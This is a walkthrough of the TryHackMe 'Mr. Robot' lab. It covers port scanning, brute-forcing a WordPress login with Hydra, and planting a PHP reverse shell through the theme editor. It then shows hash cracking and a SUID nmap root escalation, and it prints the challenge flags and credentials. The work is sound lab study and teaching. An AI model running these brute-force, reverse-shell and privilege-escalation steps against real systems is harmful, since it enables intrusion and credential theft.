# TryHackMe: Mr. Robot Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Platform](https://img.shields.io/badge/Platform-TryHackMe-red)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Penetration%20Testing-green)

A complete walkthrough of the **Mr. Robot** machine on TryHackMe. This writeup documents the reconnaissance, WordPress enumeration, credential brute-forcing, remote code execution through a theme template, offline hash cracking, and privilege escalation through an outdated SUID binary.

---

## Table of Contents

- [Overview](#overview)
- [Environment](#environment)
- [Attack Summary](#attack-summary)
- [1. Reconnaissance](#1-reconnaissance)
- [2. Web Enumeration](#2-web-enumeration)
- [3. Credential Brute-Forcing](#3-credential-brute-forcing)
- [4. Initial Access](#4-initial-access)
- [5. Shell Stabilization](#5-shell-stabilization)
- [6. Lateral Movement](#6-lateral-movement)
- [7. Privilege Escalation](#7-privilege-escalation)
- [Flags](#flags)
- [Lessons Learned](#lessons-learned)
- [Tools Used](#tools-used)
- [References](#Resources-used-to-solve-this-Challange-and-References)

---

## Overview

| Field        | Value                              |
|--------------|------------------------------------|
| Machine      | Mr. Robot                          |
| Platform     | TryHackMe                          |
| Difficulty   | Medium                             |

---

## Environment

| Component         | Details                       |
|-------------------|-------------------------------|
| Attacker Machine  | Kali Linux                    |
| Attacker IP       | <Attacker_IP>              |
| Target            | <Target_IP>                 |

---

## Attack Summary

The attack chain progresses through the following stages:

1. **Port scanning** revealed SSH (22), HTTP (80), and HTTPS (443).
2. **Directory enumeration** identified a WordPress installation and a publicly readable `robots.txt`.
3. **robots.txt** disclosed a password dictionary and the first key.
4. **Credential brute-forcing** against the WordPress login recovered a valid username and password.
5. **Remote code execution** was achieved by replacing a theme template with a PHP reverse shell.
6. **Lateral movement** to the user `robot` was achieved by cracking an MD5 hash stored in a readable file.
7. **Privilege escalation** exploited an outdated `nmap` binary with the SUID bit set, using its interactive mode to spawn a root shell.

---

## 1. Reconnaissance

### Nmap Service, Version and Operating system Detection Scan using `nmap`

**Objective:** Identify the target's exposed attack surface, Identify open ports, services and versions.


```bash
nmap -sC -sV -O -oN Nmap-Scan.txt <Target_IP>
```
**Command Breakdown:**
- -sC : Default Script Scan to detect vulnerabilities
- -sV : Service and Version Detection
- -O  : Overating system Detection
- -oN : Save output as .TXT file

**Observations:**

```bash
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

## 2. Web Enumeration

### 2.1 Directory Enumeration using `ffuf`

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt:FUZZ -u http://<Target_IP>/FUZZ -t 200 -c -mc 200
```

```bash
wp-login                [Status: 200, Size: 2606, Words: 115, Lines: 53, Duration: 3749ms]
robots                  [Status: 200, Size: 41, Words: 2, Lines: 4, Duration: 194ms]
license                 [Status: 200, Size: 309, Words: 25, Lines: 157, Duration: 171ms]
sitemap                 [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 312ms]
```

### 2.2 Manual Web Enumeration

The `robots.txt` file disclosed two resources that were not intended for public access:

```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

* `key-1-of-3.txt` is the first key of the challenge.
* `fsocity.dic` is a password dictionary, maybe contains useful credentilas.

Let's Download 1st key & dictionary file in our Machine using **`wget`**:

```bash
wget "http://Tar/key-1-of-3.txt"
wget http://<Target_IP/fsocity.dic
```

```bash
cat key-1-of-3.txt
************************************
```

---

## 3. Credential Harvesting

### 3.1 Preparing the Wordlist

The dictionary contains many repeated entries, which would slow the attack considerably. It was reduced to unique values before use:

```bash
wc -w fsocity.dic
sort fsocity.dic | uniq -d > f-list
sort fsocity.dic | uniq -u >> f-list
wc -w f-list
```

### 3.2 Identifying the Username

The WordPress login page returns the message "The password you entered for the username ... is incorrect" when the username is valid. This response difference was used to confirm the account name `elliot`.

### 3.3 Brute-Forcing the Password using `Hydra`

Hydra was used against the login form with the failure message as the detection string:

```bash
hydra -l elliot -P f-list <Target_IP> http-post-form \
      "/wp-login.php:log=^USER^&pwd=^PASS^:F=The password you entered for the username" \
      -t 30
```

Hydra returned the password for `elliot`, which allowed authenticated access to the WordPress dashboard.


### 3.4 Manual Inspection:  /license

after manually inspecting the view-source page, got a base64 decoded string 
`ZWxsaW90OkVSMjgtMDY1Mgo=`

let's encode it using CyberChef https://gchq.github.io/CyberChef/

or 

```bash
echo -n "ZWxsaW90OkVSMjgtMDY1Mgo=" | base64 -d
```
```text
elliot:ER28-0652
```

ZWxsaW90OkVSMjgtMDY1Mgo= : elliot:ER28-0652
got the credentials,



---

## 4. Initial Access

### 4.1 Uploading a Reverse Shell


After manualy checking, this is very an old wordpress version `WordPress 4.3.1` and contains many vulnerabilities, got some points where we can upload plug-ins and update themes.
Let's try to upload a reverse shell payload

**`appearance`** --> **`editor`** --> **`404.php`** 

let's edit this php code and replace with our reverse shell payload 
https://github.com/pentestmonkey/php-reverse-shell

Download this php payload and edit the attaker IP and port
now copy the complete payload and replace that 404.php with it and update that 

now start the listener in attaker machine

```bash
nc -lvnp 4444
```
```Bash
http://<Target_IP>/wp-content/themes/twentyfifteen/404.php
```
Got the shell in netcat

---

## 5. Shell Stabilization

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z to background the listener
stty raw -echo
fg
export TERM=xterm-256color
```

---

## 6. Lateral Movement

### 6.1 Discovering Readable Files

The home directory of the user `robot` contained the second key and a password hash file:

```bash
cd home/robot
ls
key-2-of-3.txt
password.raw-md5

cat key-2-of-3.txt
cat: key-2-of-3.txt: Permission denied

cat password.raw-md5
robot:c3fcd3d76192e4007dfb496cca67e13b
```

The second key was not readable as `daemon`. The file `password.raw-md5` contained an MD5 hash for the `robot` account.

### 6.2 Cracking the MD5 Hash

so lets crack this md5 first:

https://crackstation.net/

or

Crack the md5 hash using **`hashcat`** Kali Tool

lets save this md5 hash in our linux as `hash_file`

```bash
hashcat -m 0 hash_file /usr/share/wordlists/rockyou.txt
```

`abcdefghijklmnopqrstuvwxyz`


### 6.3 Switching to robot

lets switch the user to robot

```bash
su robot
Password: abcdefghijklmnopqrstuvwxyz
```

```bash
cat key-2-of-3.txt
*****************************
```


Got the 2nd key

---

## 7. Privilege Escalation

### 7.1 Searching for SUID Binaries

```bash
find / -perm -u=s -type f 2> /dev/null
```
```bash
/usr/local/bin/nmap
```

The search returned `/usr/local/bin/nmap` with the SUID bit set. This is unusual for a system utility, and the binary is an old release that supports interactive mode.

### 7.2 Spawning a Root Shell with nmap

Older versions of `nmap` provide an interactive mode that allows shell commands to be executed. Because the binary runs with root privileges through SUID, the shell inherits root access:

You can get this command here:
https://gtfobins.org/gtfobins/nmap/#shell


```bash
$ nmap --interactive
nmap --interactive
Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> 
```

```bash
nmap> !sh
!sh
root@ip-:/# 
```

```bash
cd root
cat key-3-of-3.txt
**********************
```
Got the 3rd Key

---

## Flags: 

```text
Key 1 : 073403c8a58a1f80d943455fb30724b9
Key 2 : 822c73956184f694993bede3eb39f959
Key 3 : 04787ddef27c3dee1ee161b21670b4e4
```

---

## Lessons Learned

- **Do not list sensitive files in robots.txt.** The file was intended to keep crawlers out of certain paths, but it effectively advertised the password dictionary and the first key to anyone who read it.
- **Enforce account lockout and rate limiting on login forms.** Brute-forcing the WordPress login succeeded because no meaningful throttling was in place.
- **Restrict who can edit theme files.** Access to the theme editor allowed arbitrary PHP code to be stored and executed on the server.
- **Avoid MD5 for password storage.** MD5 is fast to compute and is available in precomputed lookup tables, so a hash stored in a readable file is trivially recovered.
- **Protect user home directories.** Files left in `/home/robot` were readable by the `daemon` account, which exposed the password hash.
- **Audit SUID binaries regularly.** Setting the SUID bit on an interactive, outdated utility such as `nmap` gives any user who can execute it a direct route to root.

---

## Tools Used

| Tool        | Purpose                                              |
|-------------|------------------------------------------------------|
| Nmap        | Port scanning and service fingerprinting             |
| Gobuster    | Web directory enumeration                            |
| Hydra       | Brute-forcing the WordPress login form               |
| Netcat      | Reverse shell listener                               |
| Python3     | Shell upgrade to a fully interactive TTY             |
| CrackStation| Online lookup for the MD5 hash                       |
| hashcat     | To Crack Hashes offline                                                     |
| wget        | Online content downloader linux Tool                                                     |

***

## Resources used to solve this Challange and References

- [Mr Robot CTF Room](https://tryhackme.com/room/mrrobot)
- [PHP Payload](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php)
- [Crack Station](https://crackstation.net/)
- [GTFOBins Nmap Script](https://gtfobins.org/gtfobins/nmap/#shell)
- [CyberChef](https://gchq.github.io/CyberChef/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [Nmap Documentation](https://nmap.org/book/man.html)
- [WordPress Documentation](https://wordpress.org/documentation/)

---

## Disclaimer

This document is intended for educational and professional portfolio purposes. Testing was performed only within authorized lab environments. No unauthorized systems were accessed.

---

**Author:** Faijan Ansari

**GitHub:** https://github.com/thc-faijan

**LinkedIn:** https://www.limkedin.com/in/thc-faijan 

**TryHackMe:** https://tryhackme.com/p/ThcFaijan

**Writeup Type:** Technical Security Assessment